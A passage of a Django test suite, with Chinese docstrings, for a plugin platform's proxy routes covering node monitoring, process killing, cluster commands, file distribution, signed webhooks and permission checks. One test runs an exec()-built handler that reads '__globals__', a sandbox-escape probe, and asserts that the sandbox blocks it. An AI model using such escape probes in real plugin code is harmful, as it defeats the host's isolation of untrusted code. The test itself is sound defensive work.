    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_node_usage(self, mock_get):
        """节点使用率代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_node_usage.return_value = {'cpu': 50, 'memory': 60}
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/node/usage', {
            'node_uuid': '00000000-0000-0000-0000-000000000000',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_node_events(self, mock_get):
        """节点事件列表代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_node_events.return_value = []
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/node/events', {
            'node_uuid': '00000000-0000-0000-0000-000000000000',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_create_event(self, mock_get):
        """创建节点事件代理接口应转发到插件实例并返回事件。"""
        mock_plugin = MagicMock()
        mock_event = MagicMock()
        mock_event.event_id = 'event-123'
        mock_plugin.create_node_event.return_value = mock_event
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/node/event/create', {
            'node_uuid': '00000000-0000-0000-0000-000000000000',
            'type': 'test',
            'desc': 'test event',
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_node_alarm(self, mock_get):
        """节点告警配置查询代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_node_alarm.return_value = {'threshold': 90}
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/node/alarm', {
            'node_uuid': '00000000-0000-0000-0000-000000000000',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_set_alarm(self, mock_get):
        """设置节点告警代理接口应把完整告警配置转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.set_node_alarm.return_value = None
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/node/alarm/set', {
            'node_uuid': '00000000-0000-0000-0000-000000000000',
            'settings': {
                'enable': True,
                'delay_seconds': 30,
                'interval': 60,
                'cpu': {'enable': True, 'threshold': 80},
                'network': {
                    'enable': True,
                    'send_threshold': 1024,
                    'send_threshold_unit': 'KiB/s',
                    'receive_threshold': 2048,
                    'receive_threshold_unit': 'KiB/s',
                },
            },
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_node_performance(self, mock_get):
        """节点性能历史代理接口应携带时间范围转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_node_performance.return_value = {'data': []}
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/node/performance', {
            'node_uuid': '00000000-0000-0000-0000-000000000000',
            'start_time': '2024-01-01T00:00:00',
            'end_time': '2024-01-02T00:00:00',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_node_processes(self, mock_get):
        """节点进程列表代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_node_processes.return_value = []
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/node/processes', {
            'node_uuid': '00000000-0000-0000-0000-000000000000',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_kill_process(self, mock_get):
        """终止节点进程代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.kill_node_process.return_value = None
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/node/process/kill', {
            'node_uuid': '00000000-0000-0000-0000-000000000000',
            'pid': 1234,
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_kill_process_requires_user_permission(self, mock_get):
        """普通用户终止进程应被 403 拒绝且不得触达插件。"""
        mock_plugin = MagicMock()
        mock_get.return_value = mock_plugin
        self.auth_client(self.regular_token)
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/node/process/kill', {
            'node_uuid': '00000000-0000-0000-0000-000000000000',
            'pid': 1234,
        }, format='json')
        self.assertEqual(resp.status_code, 403)
        mock_plugin.kill_node_process.assert_not_called()

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_list_groups(self, mock_get):
        """分组列表代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_groups.return_value = []
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/groups')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_list_groups_rejects_invalid_pagination(self, mock_get):
        """非法分页参数应被 400 拒绝且不触达插件。"""
        mock_plugin = MagicMock()
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/groups', {
            'page': 'abc',
            'pageSize': '20',
        })
        data = resp.json()

        self.assertEqual(resp.status_code, 400)
        self.assertEqual(data['status'], -1)
        mock_plugin.get_groups.assert_not_called()

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_group_detail(self, mock_get):
        """分组详情代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_group = MagicMock()
        mock_group.id = 1
        mock_group.name = 'test-group'
        mock_group.description = ''
        mock_group.leader_id = None
        mock_plugin.get_group.return_value = mock_group
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/group/detail', {
            'group_id': '1',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_group_nodes(self, mock_get):
        """分组成员列表代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_group_nodes.return_value = []
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/group/nodes', {
            'group_id': '1',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_create_group(self, mock_get):
        """创建分组代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_group = MagicMock()
        mock_group.id = 1
        mock_plugin.create_group.return_value = mock_group
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/group/create', {
            'name': 'new-group',
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_update_group(self, mock_get):
        """更新分组代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_group = MagicMock()
        mock_group.id = 1
        mock_plugin.update_group.return_value = mock_group
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/group/update', {
            'group_id': '1',
            'name': 'updated-group',
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_delete_group(self, mock_get):
        """删除分组代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.delete_group.return_value = None
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/group/delete', {
            'group_id': '1',
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_execute_command(self, mock_get):
        """执行命令代理接口应携带当前用户身份转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.execute_command.return_value = 'task-uuid-123'
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/command/execute', {
            'group_id': '1',
            'shell': 'echo hello',
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        mock_plugin.execute_command.assert_called_once()
        self.assertEqual(mock_plugin.execute_command.call_args.kwargs['user_id'], self.admin_user.id)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_execute_command_requires_user_permission(self, mock_get):
        """普通用户执行集群命令应被 403 拒绝且不得触达插件。"""
        mock_plugin = MagicMock()
        mock_get.return_value = mock_plugin
        self.auth_client(self.regular_token)
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/command/execute', {
            'group_id': '1',
            'shell': 'echo hello',
        }, format='json')
        self.assertEqual(resp.status_code, 403)
        mock_plugin.execute_command.assert_not_called()

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_command_info(self, mock_get):
        """命令详情代理接口应携带操作者上下文转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_command_info.return_value = {'shell': 'echo hello'}
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/command/info', {
            'task_uuid': 'task-uuid-123',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        actor_context = mock_plugin.get_command_info.call_args.kwargs['actor_context']
        self.assertTrue(actor_context['is_superuser'])
        self.assertEqual(actor_context['user_id'], self.admin_user.id)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_command_results(self, mock_get):
        """命令节点结果代理接口应携带操作者上下文转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_command_node_results.return_value = []
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/command/results', {
            'task_uuid': 'task-uuid-123',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        actor_context = mock_plugin.get_command_node_results.call_args.kwargs['actor_context']
        self.assertTrue(actor_context['is_superuser'])
        self.assertEqual(actor_context['user_id'], self.admin_user.id)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_command_output(self, mock_get):
        """命令输出代理接口应携带操作者上下文转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_command_result.return_value = {'lines': []}
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/command/output', {
            'task_uuid': 'task-uuid-123',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        actor_context = mock_plugin.get_command_result.call_args.kwargs['actor_context']
        self.assertTrue(actor_context['is_superuser'])
        self.assertEqual(actor_context['user_id'], self.admin_user.id)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_command_output_rejects_invalid_max_lines(self, mock_get):
        """非法 max_lines 参数应被 400 拒绝且不触达插件。"""
        mock_plugin = MagicMock()
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/command/output', {
            'task_uuid': 'task-uuid-123',
            'max_lines': 'abc',
        })
        data = resp.json()

        self.assertEqual(resp.status_code, 400)
        self.assertEqual(data['status'], -1)
        mock_plugin.get_command_result.assert_not_called()

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_command_info_api_allows_regular_user_for_authorized_group(self, mock_get):
        """有分组访问授权与读权限的普通用户应能查看命令详情。"""
        from django.core.cache import cache
        from src.apps.plugin.base import BasePlugin, PluginContext
        from src.apps.plugin.core.event_bus import EventBus
        from src.apps.plugin.core.registry import PluginRegistry
        from src.apps.group.commandExecution.models import ClusterExecute
        from src.apps.group.manager.models import GroupAccessPolicy
        from src.apps.core.authz.resource import invalidate_resource_authz_cache
        from src.apps.permission_manager.models import ResourceGrant, UserGroupMembership

        class RuntimePlugin(BasePlugin):
            """最小运行时插件桩：作为注册表 get_plugin 的返回值。"""
            def on_load(self):
                """加载时无需初始化动作。"""
                pass

        role = self.create_permission_group(
            'plugin command reader', permissions=['cluster.command.read']
        )
        UserGroupMembership.objects.get_or_create(
            user=self.regular_user, group=role, context_hash='global', defaults={'contexts': {}},
        )
        cache.clear()
        group = self.create_group('plugin-api-command-allowed', leader=self.admin_user)
        GroupAccessPolicy.objects.create(group=group, user=self.regular_user)
        ResourceGrant.objects.create(
            principal_type='user',
            principal_id=self.regular_user.id,
            scope_type='node_group',
            scope_id=str(group.id),
            effect='allow',
            permission_codes=['cluster.group.read'],
        )
        invalidate_resource_authz_cache(immediate=True)
        task = ClusterExecute.objects.create(
            group=group,
            user=self.admin_user,
            shell='uptime',
            base_path='/tmp',
            phase='completed',
        )
        runtime_plugin = RuntimePlugin()
        runtime_plugin.plugin_id = self.plugin.name
        runtime_plugin.set_context(PluginContext(
            plugin_id=self.plugin.name,
            event_bus=EventBus(),
            registry=PluginRegistry(),
            permissions=['command.read'],
            plugin_dir=f'/tmp/{self.plugin.name}',
        ))
        mock_get.return_value = runtime_plugin

        self.auth_client(self.regular_token)
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/command/info', {
            'task_uuid': str(task.uuid),
        })

        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.assertEqual(data['data']['shell'], 'uptime')

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_command_info_api_hides_cross_group_task(self, mock_get):
        """跨分组的命令任务对普通用户不可见，响应不得携带任务数据。"""
        from django.core.cache import cache
        from src.apps.plugin.base import BasePlugin, PluginContext
        from src.apps.plugin.core.event_bus import EventBus
        from src.apps.plugin.core.registry import PluginRegistry
        from src.apps.group.commandExecution.models import ClusterExecute
        from src.apps.group.manager.models import GroupAccessPolicy
        from src.apps.core.authz.resource import invalidate_resource_authz_cache
        from src.apps.permission_manager.models import ResourceGrant, UserGroupMembership

        class RuntimePlugin(BasePlugin):
            """最小运行时插件桩：作为注册表 get_plugin 的返回值。"""
            def on_load(self):
                """加载时无需初始化动作。"""
                pass

        role = self.create_permission_group(
            'plugin command reader cross', permissions=['cluster.command.read']
        )
        UserGroupMembership.objects.get_or_create(
            user=self.regular_user, group=role, context_hash='global', defaults={'contexts': {}},
        )
        cache.clear()
        allowed_group = self.create_group('plugin-api-command-visible', leader=self.admin_user)
        denied_group = self.create_group('plugin-api-command-hidden', leader=self.admin_user)
        GroupAccessPolicy.objects.create(group=allowed_group, user=self.regular_user)
        ResourceGrant.objects.create(
            principal_type='user',
            principal_id=self.regular_user.id,
            scope_type='node_group',
            scope_id=str(allowed_group.id),
            effect='allow',
            permission_codes=['cluster.group.read'],
        )
        invalidate_resource_authz_cache(immediate=True)
        task = ClusterExecute.objects.create(
            group=denied_group,
            user=self.admin_user,
            shell='whoami',
            base_path='/tmp',
            phase='completed',
        )
        runtime_plugin = RuntimePlugin()
        runtime_plugin.plugin_id = self.plugin.name
        runtime_plugin.set_context(PluginContext(
            plugin_id=self.plugin.name,
            event_bus=EventBus(),
            registry=PluginRegistry(),
            permissions=['command.read'],
            plugin_dir=f'/tmp/{self.plugin.name}',
        ))
        mock_get.return_value = runtime_plugin

        self.auth_client(self.regular_token)
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/command/info', {
            'task_uuid': str(task.uuid),
        })

        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)
        self.assertNotIn('data', data)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_create_distribution(self, mock_get):
        """创建文件分发任务代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.create_distribution_task.return_value = 'dist-uuid-123'
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.post(f'/api/plugins/{self.plugin.name}/distribution/create', {
            'group_id': '1',
            'files': [{'hash': 'abc', 'file_name': 'test.txt'}],
            'receive_directory': '/tmp',
        }, format='json')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_list_distribution(self, mock_get):
        """分发任务列表代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_distribution_tasks.return_value = []
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/distribution/tasks')
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_proxy_distribution_detail(self, mock_get):
        """分发任务详情代理接口应转发到插件实例。"""
        mock_plugin = MagicMock()
        mock_plugin.get_distribution_task.return_value = {'uuid': 'dist-uuid-123'}
        mock_get.return_value = mock_plugin
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/distribution/detail', {
            'task_uuid': 'dist-uuid-123',
        })
        self.assertEqual(resp.status_code, 200)
        data = resp.json()
        self.assertEqual(data['status'], 1)


class PluginRouteTests(BaseTestCase):
    """插件动态 API 路由测试：处理器执行、错误响应、SDK 上下文与签名路由。"""

    def setUp(self):
        """准备启用插件并向注册表登记 mock 运行时实例。"""
        super().setUp()
        self.plugin = self.create_plugin(name='route-plugin', status='enabled')
        _reset_singletons()
        plugin_manager.registry.register_plugin(MagicMock(plugin_id=self.plugin.name), MagicMock())

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_api_routes')
    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_plugin')
    def test_custom_route_handler(self, mock_get_plugin, mock_routes):
        """未注册处理器的自定义路由应返回 200 或 404 而非崩溃。"""
        mock_get_plugin.return_value = MagicMock()
        mock_routes.return_value = {}
        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.id}/custom/path')
        self.assertIn(resp.status_code, [200, 404])

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_context')
    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_api_routes')
    def test_custom_route_error_returns_detail(self, mock_routes, mock_context):
        """路由处理器异常应返回 500 与结构化错误详情。"""

        def boom(req):
            """抛异常的桩处理器，用于验证错误响应结构。"""
            raise RuntimeError('route exploded')

        mock_routes.return_value = {
            self.plugin.name: [{
                'path': 'boom',
                'handler': boom,
                'methods': ['GET'],
                'required_permission': 'managePlugins',
            }]
        }
        mock_context.return_value = MagicMock(
            permissions=[],
            plugin_dir='/tmp/route-plugin',
            sandbox_disabled=True,
        )

        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/boom')

        self.assertEqual(resp.status_code, 500)
        data = resp.json()
        self.assertEqual(data['status'], 0)
        self.assertIn('RuntimeError', self._get_message_text(data))
        self.assertIn('route exploded', self._get_message_text(data))
        self.assertEqual(data['data']['error']['route'], 'boom')
        self.assertEqual(data['data']['error']['message'], 'route exploded')

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_api_routes')
    def test_custom_route_binds_sdk_context_through_registry(self, mock_routes):
        """动态路由必须经 Registry 绑定 SDK 上下文，不能直接执行插件函数。"""
        from src.plugin_sdk.runtime import get_context
        from src.util.response_serializers import api_success

        def route_handler(req):
            """路由处理桩：返回 SDK 上下文是否已绑定。"""
            return api_success(data={'sdk_context_bound': get_context() is not None})

        mock_routes.return_value = {
            self.plugin.name: [{
                'path': 'sdk-context',
                'handler': route_handler,
                'methods': ['GET'],
                'required_permission': 'managePlugins',
            }]
        }

        self.auth_client()
        response = self.client.get(f'/api/plugins/{self.plugin.name}/sdk-context')

        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json()['data']['sdk_context_bound'])

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_api_routes')
    def test_custom_route_preserves_raw_body_after_serializer_validation(
        self,
        mock_routes: MagicMock,
    ) -> None:
        """动态路由完成 DRF 校验后仍必须能读取原始请求体。"""
        from src.util.response_serializers import api_success

        def route_handler(req: object) -> object:
            """返回插件处理器实际读到的原始 JSON 文本。"""
            raw_body = getattr(req, 'body')
            return api_success(data={'raw_body': raw_body.decode('utf-8')})

        mock_routes.return_value = {
            self.plugin.name: [{
                'path': 'raw-body',
                'handler': route_handler,
                'methods': ['POST'],
                'required_permission': 'managePlugins',
            }]
        }

        self.auth_client()
        response = self.client.post(
            f'/api/plugins/{self.plugin.name}/raw-body',
            data=b'{"mode":"proxy"}',
            content_type='application/json',
        )

        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['raw_body'], '{"mode":"proxy"}')

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_api_routes')
    def test_signed_webhook_route_accepts_anonymous_post_after_verification(self, mock_routes):
        """强签名路由只绕过用户 JWT，验证器必须先接受原始请求。"""
        from src.util.response_serializers import api_success

        handler = MagicMock(return_value=api_success(data={'accepted': True}))
        verifier = MagicMock(return_value=True)
        mock_routes.return_value = {
            self.plugin.name: [{
                'path': 'webhooks/repository',
                'handler': handler,
                'methods': ['POST'],
                'authentication': 'signed_webhook',
                'max_body_bytes': 1024,
                'webhook_verifier': verifier,
            }]
        }

        response = self.client.post(
            f'/api/plugins/{self.plugin.name}/webhooks/repository',
            data=b'{"ref":"refs/heads/main"}',
            content_type='application/json',
        )

        self.assertEqual(response.status_code, 200)
        self.assertTrue(response.json()['data']['accepted'])
        verifier.assert_called_once()
        handler.assert_called_once()

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_api_routes')
    def test_signed_webhook_route_rejects_oversized_body_before_handler(self, mock_routes):
        """超过 max_body_bytes 的签名路由请求应在验证器与处理器之前被 413 拒绝。"""
        handler = MagicMock()
        verifier = MagicMock(return_value=True)
        mock_routes.return_value = {
            self.plugin.name: [{
                'path': 'webhooks/repository',
                'handler': handler,
                'methods': ['POST'],
                'authentication': 'signed_webhook',
                'max_body_bytes': 8,
                'webhook_verifier': verifier,
            }]
        }

        response = self.client.post(
            f'/api/plugins/{self.plugin.name}/webhooks/repository',
            data=b'{"payload":"too-large"}',
            content_type='application/json',
        )

        self.assertEqual(response.status_code, 413)
        verifier.assert_not_called()
        handler.assert_not_called()

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_api_routes')
    def test_signed_webhook_route_rejects_missing_or_failed_verifier(self, mock_routes):
        """缺少签名校验器或校验失败时，请求应被 403 拒绝且不触达处理器。"""
        handler = MagicMock()
        mock_routes.return_value = {
            self.plugin.name: [{
                'path': 'webhooks/repository',
                'handler': handler,
                'methods': ['POST'],
                'authentication': 'signed_webhook',
                'max_body_bytes': 1024,
            }]
        }

        missing = self.client.post(
            f'/api/plugins/{self.plugin.name}/webhooks/repository',
            data=b'{}', content_type='application/json',
        )
        self.assertEqual(missing.status_code, 403)
        handler.assert_not_called()

        verifier = MagicMock(return_value=False)
        mock_routes.return_value[self.plugin.name][0]['webhook_verifier'] = verifier
        rejected = self.client.post(
            f'/api/plugins/{self.plugin.name}/webhooks/repository',
            data=b'{}', content_type='application/json',
        )
        self.assertEqual(rejected.status_code, 403)
        verifier.assert_called_once()
        handler.assert_not_called()

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_api_routes')
    def test_authenticated_route_requires_user_but_no_business_permission(self, mock_routes):
        """required_permission 为 authenticated 的路由只要求登录态，不校验业务权限。"""
        from src.util.response_serializers import api_success

        handler = MagicMock(return_value=api_success(data={'authenticated': True}))
        mock_routes.return_value = {
            self.plugin.name: [{
                'path': 'sso-ticket',
                'handler': handler,
                'methods': ['POST'],
                'required_permission': 'authenticated',
            }]
        }

        unauthenticated = self.client.post(
            f'/api/plugins/{self.plugin.name}/sso-ticket',
            data={},
            content_type='application/json',
        )
        self.assertEqual(unauthenticated.status_code, 401)
        handler.assert_not_called()

        self.auth_client()
        authenticated = self.client.post(
            f'/api/plugins/{self.plugin.name}/sso-ticket',
            data={},
            content_type='application/json',
        )
        self.assertEqual(authenticated.status_code, 200)
        handler.assert_called_once()

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_context')
    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_api_routes')
    def test_custom_route_allows_framework_reflection_but_blocks_plugin_reflection(self, mock_routes, mock_context):
        """路由处理器内的框架反射应放行，插件代码访问危险属性应被沙箱拦截为 403。"""
        plugin_context = MagicMock(
            permissions=[],
            plugin_dir='/tmp/route-plugin',
            sandbox_disabled=False,
        )
        mock_context.return_value = plugin_context

        def platform_helper(func):
            """框架侧反射助手：读取回调签名供路由处理器使用。"""
            import inspect
            return str(inspect.signature(func))

        from src.util.response_serializers import api_success
        namespace = {
            '__name__': f'plugins.{self.plugin.name}.backend',
            'api_success': api_success,
            'platform_helper': platform_helper,
        }
        exec(
            'def route_handler(req):\n'
            '    def callback(value: int = 1) -> int:\n'
            '        return value\n'
            '    return api_success(data=platform_helper(callback))\n'
            '\n'
            'def unsafe_route_handler(req):\n'
            '    return getattr(unsafe_route_handler, "__globals__")\n',
            namespace,
        )

        mock_routes.return_value = {
            self.plugin.name: [
                {
                    'path': 'inspect',
                    'handler': namespace['route_handler'],
                    'methods': ['GET'],
                    'required_permission': 'managePlugins',
                },
                {
                    'path': 'escape',
                    'handler': namespace['unsafe_route_handler'],
                    'methods': ['GET'],
                    'required_permission': 'managePlugins',
                },
            ],
        }

        self.auth_client()
        resp = self.client.get(f'/api/plugins/{self.plugin.name}/inspect')
        self.assertEqual(resp.status_code, 200)
        self.assertEqual(resp.json()['status'], 1)
        self.assertIn('value', resp.json()['data'])

        resp = self.client.get(f'/api/plugins/{self.plugin.name}/escape')
        # 沙箱危险属性拦截属授权拒绝，统一映射 403——500 会把权限拒绝
        # 伪装成内部错误（与流订阅拒绝映射同一口径）
        self.assertEqual(resp.status_code, 403)
        data = resp.json()
        self.assertEqual(data['status'], 0)
        self.assertEqual(data['data']['error']['error_type'], 'PluginExecutionError')
        self.assertIn('无权访问危险属性: __globals__', data['data']['error']['message'])

    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_context')
    @patch('src.apps.plugin.api.plugin_api.plugin_manager.registry.get_all_api_routes')
    def test_route_stream_access_denied_maps_to_403(self, mock_routes, mock_context):
        """宿主流订阅门禁拒绝（含沙箱包装形态）必须映射为 403 而非 500。"""
        from src.apps.plugin.core.sandbox import PluginExecutionError
        from src.apps.plugin.ports.realtime import StreamAccessDenied

        mock_context.return_value = MagicMock(
            permissions=['managePlugins'],
            plugin_dir='/tmp/route-plugin',
            sandbox_disabled=True,
        )

        def denied_raw(req):
            """直接抛出 StreamAccessDenied 的桩处理器。"""
            raise StreamAccessDenied('用户 99 无权订阅流 plugin/x/jobs/1/stdout')

        def denied_wrapped(req):
            """将 StreamAccessDenied 包装为 PluginExecutionError 的桩处理器。"""
            try:
                raise StreamAccessDenied('用户 99 无权订阅流 plugin/x/jobs/1/stdout')
            except StreamAccessDenied as error:
                raise PluginExecutionError(
                    self.plugin.name, str(error), 'StreamAccessDenied',
                ) from error

        mock_routes.return_value = {
            self.plugin.name: [
                {
                    'path': 'denied-raw',
                    'handler': denied_raw,
                    'methods': ['GET'],
                    'required_permission': 'managePlugins',
                },
                {
                    'path': 'denied-wrapped',
                    'handler': denied_wrapped,
                    'methods': ['GET'],
                    'required_permission': 'managePlugins',
                },
            ],
        }

        self.auth_client()
        for route in ('denied-raw', 'denied-wrapped'):
            resp = self.client.get(f'/api/plugins/{self.plugin.name}/{route}')
            self.assertEqual(resp.status_code, 403, f'{route} 应返回 403')
            data = resp.json()
            self.assertEqual(data['status'], 0)
            self.assertIn('无权订阅流', data['message']['fallback'])

    def test_plugin_route_template_rejects_redos_prone_patterns(self):
        """路由模板应拒绝超长模式、多个 path 参数与重复参数名等易引发 ReDoS 的写法。"""
        from src.apps.plugin.api.plugin_api import _compile_plugin_route, _match_plugin_route

        with self.assertRaises(ValueError):
            _compile_plugin_route('x' * 201)
        with self.assertRaises(ValueError):
            _compile_plugin_route('files/<path:rest>/tail')
        with self.assertRaises(ValueError):
            _compile_plugin_route('users/<str:item>/<int:item>')
        self.assertIsNone(_match_plugin_route('files/<path:rest>/tail', 'files/a/b/tail'))

    def test_get_plugin_static(self):
